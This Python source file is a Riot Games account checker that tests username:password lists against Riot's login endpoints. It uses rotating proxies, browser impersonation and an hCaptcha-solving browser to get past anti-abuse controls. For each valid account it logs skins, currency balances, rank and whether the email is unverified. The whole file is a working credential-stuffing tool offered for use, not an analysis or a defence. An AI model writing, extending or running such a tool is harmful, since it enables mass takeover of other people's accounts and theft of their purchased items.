import os
import re
import sys
import time
import json
import base64
import threading
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor

try:
    from curl_cffi import requests
    from colorama import init, Fore, Style
except ImportError:
    print("Missing required libraries. Please run: pip install -r requirements.txt")
    sys.exit(1)

# Ensure standard output can print utf-8 characters on Windows consoles
if sys.platform == 'win32':
    try:
        import sys
        import io
        sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace')
        sys.stderr = io.TextIOWrapper(sys.stderr.buffer, encoding='utf-8', errors='replace')
    except Exception:
        pass

# Initialize colorama
init(autoreset=True)

# Lock for console output and file writing
print_lock = threading.Lock()
file_lock = threading.Lock()

# Global statistics
stats = {
    "total": 0,
    "checked": 0,
    "hits": 0,
    "unverified": 0,
    "invalid": 0,
    "mfa": 0,
    "banned": 0,
    "errors": 0,
    "start_time": time.time()
}

# Rank Mapping index to name
RANK_MAP = {
    0: "Unrated",
    1: "Iron 1", 2: "Iron 2", 3: "Iron 3",
    4: "Bronze 1", 5: "Bronze 2", 6: "Bronze 3",
    7: "Silver 1", 8: "Silver 2", 9: "Silver 3",
    10: "Gold 1", 11: "Gold 2", 12: "Gold 3",
    13: "Platinum 1", 14: "Platinum 2", 15: "Platinum 3",
    16: "Diamond 1", 17: "Diamond 2", 18: "Diamond 3",
    19: "Ascendant 1", 20: "Ascendant 2", 21: "Ascendant 3",
    22: "Immortal 1", 23: "Immortal 2", 24: "Immortal 3",
    25: "Radiant"
}

# Currency UUIDs
CURRENCY_MAP = {
    "85ad13f7-3d1b-5128-98e5-3973347b7468": "Valorant Points (VP)",
    "e59aa87c-4cbf-517a-5983-6e81511be9b7": "Radianite Points (RP)",
    "85ca954a-4d33-4f93-94c3-2947470f1a4e": "Kingdom Credits"
}

# Sub-Region CPID mapping
CPID_REGION_MAP = {
    "euw1": "EUW",
    "eun1": "EUNE",
    "na1": "NA",
    "br1": "BR",
    "la1": "LAN",
    "la2": "LAS",
    "tr1": "TR",
    "ru": "RU",
    "oc1": "OCE",
    "kr": "KR",
    "jp1": "JP"
}

def resolve_region_name(raw_geo="", cpid="", tag_line="", json_region=""):
    if json_region:
        jr = str(json_region).strip().lower()
        if "west" in jr or jr in ["euw", "euw1"]:
            return "EUW"
        elif "nordic" in jr or "eun" in jr or "eune" in jr:
            return "EUNE"
        elif "north" in jr or jr in ["na", "na1"]:
            return "NA"
        elif jr in ["br", "brazil"]:
            return "BR"
        elif jr in ["tr", "turkey"]:
            return "TR"
        elif jr in ["ru", "russia"]:
            return "RU"
        elif jr in ["kr", "korea"]:
            return "KR"
        elif jr in ["jp", "japan"]:
            return "JP"
            
    if cpid:
        cpid_clean = str(cpid).strip().lower()
        if cpid_clean in CPID_REGION_MAP:
            return CPID_REGION_MAP[cpid_clean]
            
    if tag_line:
        tl = str(tag_line).strip().upper()
        if tl in ["EUW", "EUW1"]:
            return "EUW"
        elif tl in ["EUNE", "EUN", "EUN1"]:
            return "EUNE"
        elif tl in ["NA", "NA1"]:
            return "NA"
        elif tl in ["TR", "TR1"]:
            return "TR"
            
    if raw_geo:
        g = str(raw_geo).strip().upper()
        return g
        
    return "UNKNOWN"

# Static data cached on startup
client_version = "release-08.05-shipping-12-2374465"
riot_client_build = "111.0.0.3261.5663"
skins_database = {}

def safe_print(msg):
    with print_lock:
        sys.stdout.write(msg + "\n")
        sys.stdout.flush()

def format_proxy(proxy_str):
    proxy_str = proxy_str.strip()
    if not proxy_str:
        return None
    if not proxy_str.startswith(("http://", "https://", "socks5://")):
        proxy_str = "http://" + proxy_str
    return {
        "http": proxy_str,
        "https": proxy_str
    }

def fetch_metadata():
    global client_version, riot_client_build, skins_database
    safe_print(f"{Fore.BLUE}[*] Fetching latest game version and skin database...")
    try:
        # Fetch current client version
        v_res = requests.get("https://valorant-api.com/v1/version", timeout=10)
        if v_res.status_code == 200:
            data = v_res.json()["data"]
            client_version = data["riotClientVersion"]
            if "riotClientBuild" in data:
                riot_client_build = data["riotClientBuild"]
            safe_print(f"{Fore.GREEN}[+] Current Riot Client Version: {client_version}")
            safe_print(f"{Fore.GREEN}[+] Current Riot Client Build: {riot_client_build}")
        
        # Fetch skins catalog
        s_res = requests.get("https://valorant-api.com/v1/weapons/skins", timeout=15)
        if s_res.status_code == 200:
            skins_data = s_res.json().get("data", [])
            for skin in skins_data:
                # Add base skin
                skins_database[skin["uuid"].lower()] = skin["displayName"]
                
                # Add skin levels (some accounts store level UUIDs in entitlements)
                for lvl in skin.get("levels", []):
                    if "uuid" in lvl and "displayName" in lvl:
                        skins_database[lvl["uuid"].lower()] = lvl["displayName"]
                        
                # Add skin chromas (some accounts store chroma UUIDs in entitlements)
                for chroma in skin.get("chromas", []):
                    if "uuid" in chroma and "displayName" in chroma:
                        skins_database[chroma["uuid"].lower()] = chroma["displayName"]
                        
            safe_print(f"{Fore.GREEN}[+] Loaded {len(skins_database)} skins, levels, and chromas from Valorant API")
    except Exception as e:
        safe_print(f"{Fore.YELLOW}[!] Warning: Failed to fetch metadata ({e}). Using offline defaults.")

class RiotChecker:
    def __init__(self, username, password, proxy=None, json_region=""):
        self.username = username
        self.password = password
        self.proxy_str = proxy
        self.json_region = json_region
        self.proxy_dict = format_proxy(proxy) if proxy else None
        
        # Initialize impersonated session
        self.session = requests.Session(impersonate="chrome")
        if self.proxy_dict:
            self.session.proxies = self.proxy_dict
            
        self.session.headers = {
            "Accept": "application/json, text/plain, */*",
            "User-Agent": f"RiotClient/{riot_client_build} rso-auth (Windows;10;;Professional, x64)",
            "Content-Type": "application/json"
        }

    def login_with_captcha(self):
        try:
            # 1. Get captcha challenge data
            captcha_init_url = "https://authenticate.riotgames.com/api/v1/login"
            init_body = {
                "clientId": "riot-client",
                "language": "",
                "platform": "windows",
                "remember": True,
                "riot_identity": {
                    "language": "en_GB",
                    "state": "auth"
                },
                "sdkVersion": "23.8.0.1382",
                "type": "auth"
            }
            res_c_init = self.session.post(captcha_init_url, json=init_body, timeout=15)
            if res_c_init.status_code != 200:
                return None
            
            c_data = res_c_init.json()
            captcha_info = c_data.get("captcha")
            hcap_info = captcha_info.get("hcaptcha", {}) if captcha_info else {}
            site_key = hcap_info.get("key")
            rqdata = hcap_info.get("data", "")
            
            captcha_token_str = None
            if captcha_info and site_key:
                safe_print(f"{Fore.YELLOW}[*] Captcha challenge triggered for {self.username}. Launching browser solver...")
                # 2. Solve captcha using extension_browser
                from engine.extension_browser import get_browser
                browser = get_browser()
                captcha_token = browser.solve(
                    sitekey=site_key,
                    url="https://authenticate.riotgames.com/login/",
                    rqdata=rqdata,
                    proxy=self.proxy_str
                )
                
                if not captcha_token:
                    safe_print(f"{Fore.RED}[!] Captcha solving failed or timed out for {self.username}")
                    return None
                    
                safe_print(f"{Fore.GREEN}[+] Captcha solved! Submitting credentials for {self.username}...")
                captcha_token_str = f"hcaptcha {captcha_token}"
                
            # 3. Submit credentials
            put_body = {
                "riot_identity": {
                    "language": "en_GB",
                    "password": self.password,
                    "remember": True,
                    "username": self.username
                },
                "type": "auth"
            }
            if captcha_token_str:
                put_body["riot_identity"]["captcha"] = captcha_token_str
                
            res_put = self.session.put(captcha_init_url, json=put_body, timeout=15)
            if res_put.status_code != 200:
                return None
                
            put_json = res_put.json()
            if put_json.get("type") == "multifactor":
                return "multifactor"
                
            err = put_json.get("error")
            if err in ["auth_failure", "invalid_credentials", "bad_credentials"]:
                return "invalid_credentials"

            direct_uri = put_json.get("response", {}).get("parameters", {}).get("uri")
            if direct_uri:
                return put_json

            login_token = (
                put_json.get("success", {}).get("login_token") or
                put_json.get("response", {}).get("login_token") or
                put_json.get("login_token")
            )
            if not login_token:
                return None
                
            # 4. Exchange login_token for cookies
            token_url = "https://auth.riotgames.com/api/v1/login-token"
            token_body = {
                "authentication_type": "RiotAuth",
                "code_verifier": "",
                "login_token": login_token,
                "persist_login": True
            }
            self.session.post(token_url, json=token_body, timeout=15)
            
            # 5. Authorize to get final tokens
            auth_url = "https://auth.riotgames.com/api/v1/authorization"
            auth_body = {
                "client_id": "riot-client",
                "nonce": "1",
                "redirect_uri": "http://localhost/redirect",
                "response_type": "token id_token",
                "scope": "openid link ban lol_region email account lol"
            }
            res_final = self.session.post(auth_url, json=auth_body, timeout=15)
            if res_final.status_code == 200:
                return res_final.json()
            return None
        except Exception as e:
            safe_print(f"{Fore.RED}[!] Exception during captcha login flow: {e}")
            return None
        finally:
            try:
                from engine.extension_browser import stop_browser
                stop_browser()
            except Exception:
                pass

    def check(self, game_mode="valo"):
        try:
            captcha_res = self.login_with_captcha()
            if captcha_res == "multifactor":
                return "mfa_enabled", None
            elif captcha_res == "invalid_credentials":
                return "invalid_credentials", None
            elif isinstance(captcha_res, dict):
                auth_data = captcha_res
            else:
                return "invalid_credentials", None
            
            # Extract access & id tokens
            redirect_uri = auth_data.get("response", {}).get("parameters", {}).get("uri", "")
            if not redirect_uri:
                return "redirect_missing", None
                
            access_token_match = re.search(r"access_token=([^&]+)", redirect_uri)
            id_token_match = re.search(r"id_token=([^&]+)", redirect_uri)
            
            if not access_token_match or not id_token_match:
                return "tokens_parsing_failed", None
                
            access_token = access_token_match.group(1)
            id_token = id_token_match.group(1)
            
            # 3. Get entitlements token
            ent_url = "https://entitlements.auth.riotgames.com/api/token/v1"
            ent_headers = {
                "Authorization": f"Bearer {access_token}",
                "Content-Type": "application/json",
                "User-Agent": "RiotClient/58.0.0.4640249.4628861 rso-auth (Windows;10;;Professional, x64)"
            }
            res_ent = self.session.post(ent_url, headers=ent_headers, json={}, timeout=15)
            if res_ent.status_code != 200:
                return "entitlements_failed", None
                
            entitlements_token = res_ent.json().get("entitlements_token", "")
            if not entitlements_token:
                return "entitlements_token_empty", None
                
            # 4. Get region/shard
            geo_url = "https://riot-geo.pas.si.riotgames.com/pas/v1/product/valorant"
            geo_headers = {
                "Authorization": f"Bearer {access_token}",
                "Content-Type": "application/json"
            }
            geo_payload = {"id_token": id_token}
            res_geo = self.session.put(geo_url, headers=geo_headers, json=geo_payload, timeout=15)
            if res_geo.status_code != 200:
                return "region_lookup_failed", None
                
            region = res_geo.json().get("affinities", {}).get("live", "na").lower()
            
            # 5. Get user info (username & email status)
            puuid = ""
            email_verified = False
            full_username = self.username
            user_lol_level = 1
            userinfo_cpid = ""
            ban_info = None
            
            user_url = "https://auth.riotgames.com/userinfo"
            user_headers = {"Authorization": f"Bearer {access_token}"}
            res_user = self.session.get(user_url, headers=user_headers, timeout=15)
            
            if res_user.status_code == 200:
                user_data = res_user.json()
                puuid = user_data.get("sub", "")
                email_verified = user_data.get("email_verified", False)
                acct_info = user_data.get("acct", {})
                game_name = acct_info.get("game_name", self.username)
                tag_line = acct_info.get("tag_line", "Riot")
                full_username = f"{game_name}#{tag_line}"
                ban_info = user_data.get("ban")
                
                lol_acct = user_data.get("lol_account")
                if isinstance(lol_acct, dict):
                    user_lol_level = lol_acct.get("summoner_level", 1)
                    
                userinfo_cpid = user_data.get("original_platform_id", "")
                if not userinfo_cpid:
                    lol_sec = user_data.get("lol")
                    if isinstance(lol_sec, dict):
                        userinfo_cpid = lol_sec.get("cpid", "")
                    elif isinstance(lol_sec, list) and len(lol_sec) > 0:
                        userinfo_cpid = lol_sec[0].get("cpid", "")
            else:
                try:
                    parts = id_token.split(".")
                    id_payload = json.loads(base64.b64decode(parts[1] + "==").decode("utf-8"))
                    puuid = id_payload.get("sub", "")
                    email_verified = id_payload.get("email_verified", False) or id_payload.get("account_verified", False)
                    acct_info = id_payload.get("acct", {})
                    game_name = acct_info.get("game_name", self.username)
                    tag_line = acct_info.get("tag_line", "Riot")
                    full_username = f"{game_name}#{tag_line}"
                    if not ban_info:
                        ban_info = id_payload.get("ban")
                except Exception:
                    pass

            # Check if account is banned
            if ban_info and isinstance(ban_info, dict):
                restrictions = ban_info.get("restrictions", [])
                if restrictions or ban_info.get("code") or ban_info.get("ban_code"):
                    return "banned_account", None

            final_region = resolve_region_name(
                raw_geo=region,
                cpid=userinfo_cpid,
                tag_line=tag_line if 'tag_line' in locals() else "",
                json_region=self.json_region
            )

            account_data = {
                "username": full_username,
                "email_verified": email_verified,
                "region": final_region,
                "game_mode": game_mode
            }

            # --- VALORANT CHECKING ---
            if game_mode in ["valo", "all"]:
                game_headers = {
                    "Authorization": f"Bearer {access_token}",
                    "X-Riot-Entitlements-JWT": entitlements_token,
                    "X-Riot-ClientPlatform": "ew0KCSJwbGF0Zm9ybVR5cGUiOiAiUEMiLA0KCSJwbGF0Zm9ybV9TIjogIldpbmRvd3MiLA0KCSJwbGF0Zm9ybV9WZXIiOiAiMTAuMC4xOTA0Mi4xLjI1Ni42NCIsDQoJInBsYXRmb3JtX0NoaXAiOiAieDg2XzY0Ig0KfQ==",
                    "X-Riot-ClientVersion": client_version
                }
                
                # Wallet
                vp_balance = 0
                rp_balance = 0
                wallet_url = f"https://pd.{region}.a.pvp.net/store/v1/wallet/{puuid}"
                res_wallet = self.session.get(wallet_url, headers=game_headers, timeout=15)
                if res_wallet.status_code == 200:
                    balances = res_wallet.json().get("Balances", {})
                    vp_balance = balances.get("85ad13f7-3d1b-5128-98e5-3973347b7468", 0)
                    rp_balance = balances.get("e59aa87c-4cbf-517a-5983-6e81511be9b7", 0)
                    
                # Level
                level = 1
                lvl_url = f"https://pd.{region}.a.pvp.net/account-xp/v1/players/{puuid}"
                res_lvl = self.session.get(lvl_url, headers=game_headers, timeout=15)
                if res_lvl.status_code == 200:
                    level = res_lvl.json().get("Progress", {}).get("Level", 1)
                    
                # Competitive Rank
                rank_name = "Unrated"
                rank_url = f"https://pd.{region}.a.pvp.net/mmr/v1/players/{puuid}"
                res_rank = self.session.get(rank_url, headers=game_headers, timeout=15)
                if res_rank.status_code == 200:
                    rank_data = res_rank.json()
                    latest = rank_data.get("LatestCompetitiveUpdate")
                    rank_tier = 0
                    if latest:
                        rank_tier = latest.get("TierAfterUpdate", 0)
                    else:
                        rank_tier = rank_data.get("QueueSkills", {}).get("competitive", {}).get("CompetitiveTier", 0)
                    rank_name = RANK_MAP.get(rank_tier, "Unrated")
                    
                # Skins
                owned_skins = []
                skins_url = f"https://pd.{region}.a.pvp.net/store/v1/entitlements/{puuid}/e7c63390-eda7-46e0-bb7a-a6abdacd2433"
                res_skins = self.session.get(skins_url, headers=game_headers, timeout=15)
                if res_skins.status_code == 200:
                    entitlements = res_skins.json().get("Entitlements", [])
                    for ent in entitlements:
                        skin_id = ent.get("ItemID", "").lower()
                        if skin_id in skins_database:
                            owned_skins.append(skins_database[skin_id])
                
                account_data.update({
                    "valo_level": level,
                    "valo_rank": rank_name,
                    "valo_vp": vp_balance,
                    "valo_rp": rp_balance,
                    "valo_skins": sorted(list(set(owned_skins)))
                })

            # --- LEAGUE OF LEGENDS CHECKING ---
            if game_mode in ["lol", "all"]:
                cpid_map = {
                    "euw1": "euw", "eun1": "eun", "na1": "na",
                    "br1": "br", "la1": "la1", "la2": "la2",
                    "tr1": "tr", "ru": "ru", "oc1": "oc1",
                    "kr": "kr", "jp1": "jp"
                }
                lol_shard = "euw"
                if userinfo_cpid:
                    raw_cpid = userinfo_cpid.lower()
                    lol_shard = cpid_map.get(raw_cpid, raw_cpid.rstrip("1"))
                else:
                    try:
                        parts = id_token.split(".")
                        payload_b64 = parts[1] + "=="
                        payload_json = json.loads(base64.b64decode(payload_b64).decode("utf-8"))
                        lol_accounts = payload_json.get("lol", [])
                        if lol_accounts and isinstance(lol_accounts, list) and len(lol_accounts) > 0:
                            raw_cpid = lol_accounts[0].get("cpid", "").lower()
                            lol_shard = cpid_map.get(raw_cpid, raw_cpid.rstrip("1"))
                    except Exception:
                        lol_shard = "euw" if region.upper() in ["EU", "EUW"] else ("eun" if region.upper() == "EUNE" else "na")

                lol_headers = {
                    "Authorization": f"Bearer {access_token}",
                    "X-Riot-Entitlements-JWT": entitlements_token
                }
                
                lol_level = user_lol_level
                lol_be = 0
                lol_rp = 0
                lol_skins_count = 0
                active_shard = lol_shard
                
                all_shards = ["euw", "eun", "na", "tr", "ru", "br", "la1", "la2", "oc1"]
                target_shards = [lol_shard] + [s for s in all_shards if s != lol_shard]
                            
                for shard in target_shards:
                    urls_to_try = [
                        f"https://{shard}.store.leagueoflegends.com/storefront/v3/view/profile",
                        f"https://store.{shard}.lol.riotgames.com/storefront/v3/view/profile"
                    ]
                    found = False
                    for lol_profile_url in urls_to_try:
                        try:
                            res_lol = self.session.get(lol_profile_url, headers=lol_headers, timeout=8)
                            if res_lol.status_code == 200:
                                resp_json = res_lol.json()
                                lol_data = resp_json.get("player") if isinstance(resp_json.get("player"), dict) else resp_json
                                lvl = lol_data.get("summonerLevel", lol_data.get("level", 1))
                                be = lol_data.get("ip", lol_data.get("blueEssence", 0))
                                rp = lol_data.get("rp", lol_data.get("riotPoints", 0))
                                
                                if lvl > 1 or be > 0 or rp > 0:
                                    lol_level = lvl
                                    lol_be = be
                                    lol_rp = rp
                                    active_shard = shard
                                    found = True
                                    break
                                elif lol_level == 1 and shard == target_shards[0]:
                                    lol_level = lvl
                                    lol_be = be
                                    lol_rp = rp
                        except Exception:
                            pass
                    if found:
                        break
                        
                # Fetch LoL Inventory Skins for active shard
                for inv_url in [
                    f"https://store.{active_shard}.lol.riotgames.com/storefront/v3/view/inventory?inventoryTypes=[\"CHAMPION_SKIN\"]",
                    f"https://{active_shard}.store.leagueoflegends.com/storefront/v3/view/inventory?inventoryTypes=[\"CHAMPION_SKIN\"]"
                ]:
                    try:
                        res_inv = self.session.get(inv_url, headers=lol_headers, timeout=8)
                        if res_inv.status_code == 200:
                            inv_items = res_inv.json().get("itemSummaries", [])
                            lol_skins_count = len(inv_items)
                            if lol_skins_count > 0:
                                break
                    except Exception:
                        pass
                    
                # Refine region if active LoL shard is known
                if active_shard == "euw":
                    account_data["region"] = "EUW"
                elif active_shard in ["eun", "eune"]:
                    account_data["region"] = "EUNE"
                elif active_shard in CPID_REGION_MAP:
                    account_data["region"] = CPID_REGION_MAP[active_shard]

                account_data.update({
                    "lol_level": lol_level,
                    "lol_be": lol_be,
                    "lol_rp": lol_rp,
                    "lol_skins_count": lol_skins_count
                })

            return "success", account_data
            
        except requests.exceptions.HTTPError as e:
            return f"http_error_{e.response.status_code if e.response else 'unknown'}", None
        except Exception as e:
            return f"error_{str(e)}", None

def remove_account_from_file(username, password):
    with file_lock:
        if not os.path.exists("accounts.txt"):
            return
        try:
            with open("accounts.txt", "r", encoding="utf-8", errors="ignore") as f:
                lines = f.readlines()
            
            target = f"{username}:{password}".strip().lower()
            new_lines = []
            deleted = False
            for line in lines:
                line_str = line.strip().lower()
                if line_str == target:
                    deleted = True
                    continue
                new_lines.append(line)
            
            if deleted:
                with open("accounts.txt", "w", encoding="utf-8") as f:
                    f.writelines(new_lines)
        except Exception:
            pass

def process_account(account_item, proxies, game_mode, region_filter="1"):
    if isinstance(account_item, tuple):
        line, json_region = account_item
    else:
        line, json_region = account_item, ""

    # Parse account line
    parts = line.strip().split(":", 1)
    if len(parts) != 2:
        return
        
    username, password = parts[0].strip(), parts[1].strip()
    proxy = None
    if proxies:
        proxy = proxies[stats["checked"] % len(proxies)]
        
    checker = RiotChecker(username, password, proxy, json_region=json_region)
    status, data = checker.check(game_mode=game_mode)
    
    if not status.startswith("error") and not status.startswith("http_error") and status != "auth_init_failed":
        remove_account_from_file(username, password)
    
    with file_lock:
        stats["checked"] += 1
        
    elapsed = time.time() - stats["start_time"]
    cpm = int((stats["checked"] / elapsed) * 60) if elapsed > 0 else 0
    
    if status == "success":
        acc_reg = data['region'].upper()
        is_euw = "EUW" in acc_reg or "WEST" in acc_reg
        is_eune = "EUNE" in acc_reg or "EUN" in acc_reg or "NORDIC" in acc_reg
        is_europe = is_euw or is_eune or acc_reg in ["EU", "EUW", "EUNE"]

        if region_filter == "2" and not is_euw:
            safe_print(f"{Fore.YELLOW}[SKIPPED] {username}:{password} | Region: {data['region']} (Filtered: EUW Only) | CPM: {cpm}")
            return
        elif region_filter == "3" and not is_eune:
            safe_print(f"{Fore.YELLOW}[SKIPPED] {username}:{password} | Region: {data['region']} (Filtered: EUNE Only) | CPM: {cpm}")
            return
        elif region_filter == "4" and not is_europe:
            safe_print(f"{Fore.YELLOW}[SKIPPED] {username}:{password} | Region: {data['region']} (Filtered: Europe Only) | CPM: {cpm}")
            return
        is_verified_str = "Verified" if data['email_verified'] else "Unverified"
        
        output_format = f"==================================================\nAccount: {username}:{password}\nRiot ID: {data['username']}\nRegion: {data['region']}\nEmail Verified: {data['email_verified']}\n"
        
        hit_log = f"{Fore.GREEN}[HIT] {username}:{password} | Region: {data['region']} | Verified: {data['email_verified']}"
        
        if game_mode in ["valo", "all"]:
            skins_str = ", ".join(data['valo_skins']) if data['valo_skins'] else "None"
            output_format += (
                f"[VALORANT] Level: {data['valo_level']} | Rank: {data['valo_rank']}\n"
                f"[VALORANT Wallet] VP: {data['valo_vp']} | RP: {data['valo_rp']}\n"
                f"[VALORANT Skins] Count: {len(data['valo_skins'])}\n"
                f"Skins List: {skins_str}\n"
            )
            hit_log += f" | Valo Lvl: {data['valo_level']} ({data['valo_rank']}) | VP: {data['valo_vp']} | ValoSkins: {len(data['valo_skins'])}"
            
        if game_mode in ["lol", "all"]:
            output_format += (
                f"[LEAGUE OF LEGENDS] Level: {data['lol_level']}\n"
                f"[LoL Wallet] RP: {data['lol_rp']} | BE: {data['lol_be']}\n"
                f"[LoL Skins Count]: {data['lol_skins_count']}\n"
            )
            hit_log += f" | LoL Lvl: {data['lol_level']} | RP: {data['lol_rp']} | BE: {data['lol_be']} | LoLSkins: {data['lol_skins_count']}"
            
        output_format += "==================================================\n"
        hit_log += f" | CPM: {cpm}"
        
        with file_lock:
            stats["hits"] += 1
            if not data['email_verified']:
                stats["unverified"] += 1
                with open("unverified_emails.txt", "a", encoding="utf-8") as f:
                    f.write(output_format)
            
            with open("hits.txt", "a", encoding="utf-8") as f:
                f.write(output_format)
                
        safe_print(hit_log)
        
    elif status == "mfa_enabled":
        with file_lock:
            stats["mfa"] += 1
        safe_print(f"{Fore.YELLOW}[MFA] {username}:{password} | Multi-Factor Authentication Enabled | CPM: {cpm}")
        
    elif status == "invalid_credentials":
        with file_lock:
            stats["invalid"] += 1
        safe_print(f"{Fore.RED}[INVALID] {username}:{password} | Invalid Username/Password | CPM: {cpm}")
        
    elif status == "banned_account":
        with file_lock:
            stats["banned"] += 1
            with open("banned.txt", "a", encoding="utf-8") as f:
                f.write(f"==================================================\nAccount: {username}:{password}\nStatus: BANNED\n==================================================\n")
        safe_print(f"{Fore.RED}[BANNED] {username}:{password} | Account Banned | CPM: {cpm}")

    else:
        with file_lock:
            stats["errors"] += 1
        safe_print(f"{Fore.CYAN}[ERROR] {username}:{password} | {status} | CPM: {cpm}")

def main():
    print(rf"""{Fore.MAGENTA}
  ____  _       _      ____                 
 |  _ \(_) ___ | |_   / ___| __ _ _ __ ___  ___ 
 | |_) | |/ _ \| __| | |  _ / _` | '_ ` _ \/ _ \
 |  _ <| | (_) | |_  | |_| | (_| | | | | | |  __/
 |_| \_\_|\___/ \__|  \____|\__,_|_| |_| |_|\___| Account Checker
""")
    
    # Mode selection
    print(f"{Fore.CYAN}Select Check Mode / اختر نظام الفحص:")
    print(f"  [1] Valorant Only")
    print(f"  [2] League of Legends (LoL) Only")
    print(f"  [3] All-In-One (Valorant + League of Legends)")
    mode_choice = input(f"{Fore.YELLOW}Choice (1/2/3) [Default: 1]: {Style.RESET_ALL}").strip()
    
    if mode_choice == "2":
        game_mode = "lol"
        mode_label = "League of Legends"
    elif mode_choice == "3":
        game_mode = "all"
        mode_label = "All-In-One (Valorant + LoL)"
    else:
        game_mode = "valo"
        mode_label = "Valorant"

    # Thread count selection
    thread_input = input(f"{Fore.YELLOW}Enter Thread Count / عدد الثريدات (1-50) [Default: 5]: {Style.RESET_ALL}").strip()
    try:
        threads_count = int(thread_input)
        if threads_count < 1:
            threads_count = 1
        elif threads_count > 50:
            threads_count = 50
    except ValueError:
        threads_count = 5

    # Region filter selection
    print(f"\n{Fore.CYAN}Select Region Filter / تصفية حسب المنطقة:")
    print(f"  [1] All Regions (جميع المناطق) [Default]")
    print(f"  [2] Europe West (EUW) Only")
    print(f"  [3] EU Nordic & East (EUNE) Only")
    print(f"  [4] All Europe (EUW + EUNE)")
    region_choice = input(f"{Fore.YELLOW}Choice (1/2/3/4) [Default: 1]: {Style.RESET_ALL}").strip()
    if region_choice not in ["1", "2", "3", "4"]:
        region_choice = "1"

    # Set total active threads for browser geometry grid calculations
    try:
        from engine.extension_browser import set_total_threads
        set_total_threads(threads_count)
    except Exception:
        pass

    # Load metadata if Valorant is selected
    if game_mode in ["valo", "all"]:
        fetch_metadata()
    
    # Load accounts
    accounts = []
    seen = set()

    # 1. Load from accounts.txt if present
    accounts_txt_count = 0
    if os.path.exists("accounts.txt"):
        unique_lines = []
        with open("accounts.txt", "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line_str = line.strip()
                if ":" in line_str and line_str not in seen:
                    accounts.append((line_str, ""))
                    seen.add(line_str)
                    unique_lines.append(line)
                    accounts_txt_count += 1
        
        # Overwrite accounts.txt to remove duplicates
        with open("accounts.txt", "w", encoding="utf-8") as f:
            f.writelines(unique_lines)

    # 2. Load from Exports folder (.json files) if present
    exports_count = 0
    if os.path.exists("Exports") and os.path.isdir("Exports"):
        for filename in os.listdir("Exports"):
            if filename.endswith(".json"):
                filepath = os.path.join("Exports", filename)
                try:
                    with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
                        data = json.load(f)
                        if isinstance(data, dict):
                            username = data.get("Username") or data.get("username")
                            password = data.get("Password") or data.get("password")
                            json_region = data.get("Region") or data.get("region") or ""
                            if username and password:
                                acc_str = f"{username}:{password}"
                                if acc_str not in seen:
                                    accounts.append((acc_str, json_region))
                                    seen.add(acc_str)
                                    exports_count += 1
                except Exception:
                    pass

    if not accounts:
        safe_print(f"{Fore.RED}[!] Error: No accounts found in 'accounts.txt' or 'Exports' folder.")
        sys.exit(1)

    stats["total"] = len(accounts)
    if accounts_txt_count > 0:
        safe_print(f"{Fore.GREEN}[+] Loaded {accounts_txt_count} accounts from accounts.txt")
    if exports_count > 0:
        safe_print(f"{Fore.GREEN}[+] Loaded {exports_count} accounts from Exports folder")
    safe_print(f"{Fore.GREEN}[+] Total unique accounts loaded: {len(accounts)}")
    
    # Load proxies
    proxies = []
    if os.path.exists("proxies.txt"):
        with open("proxies.txt", "r", encoding="utf-8", errors="ignore") as f:
            proxies = [line.strip() for line in f if line.strip()]
            
    if proxies:
        safe_print(f"{Fore.GREEN}[+] Loaded {len(proxies)} proxies from proxies.txt")
    else:
        safe_print(f"{Fore.YELLOW}[!] Warning: No proxies found. Running in proxy-less mode.")
        
    safe_print(f"{Fore.BLUE}[*] Mode: {mode_label} | Region Filter: {['All', 'EUW Only', 'EUNE Only', 'All Europe'][int(region_choice)-1]} | Starting check with {threads_count} threads...\n")
    stats["start_time"] = time.time()
    
    # Thread Pool execution
    with ThreadPoolExecutor(max_workers=threads_count) as executor:
        for account in accounts:
            executor.submit(process_account, account, proxies, game_mode, region_choice)
            
    # Session summary report
    elapsed = time.time() - stats["start_time"]
    safe_print("\n" + "="*50)
    safe_print(f"{Fore.MAGENTA}Checker Session Summary:")
    safe_print(f"Mode: {mode_label}")
    safe_print(f"Region Filter: {['All', 'EUW Only', 'EUNE Only', 'All Europe'][int(region_choice)-1]}")
    safe_print(f"Elapsed Time: {elapsed:.2f} seconds")
    safe_print(f"Total Accounts Checked: {stats['checked']}/{stats['total']}")
    safe_print(f"{Fore.GREEN}Hits (Working Accounts): {stats['hits']}")
    safe_print(f"{Fore.GREEN}Unverified Email Hits: {stats['unverified']}")
    safe_print(f"{Fore.YELLOW}MFA Accounts: {stats['mfa']}")
    safe_print(f"{Fore.RED}Banned Accounts: {stats['banned']}")
    safe_print(f"{Fore.RED}Invalid Accounts: {stats['invalid']}")
    safe_print(f"{Fore.CYAN}Connection/API Errors: {stats['errors']}")
    safe_print("="*50)
    
if __name__ == "__main__":
    main()
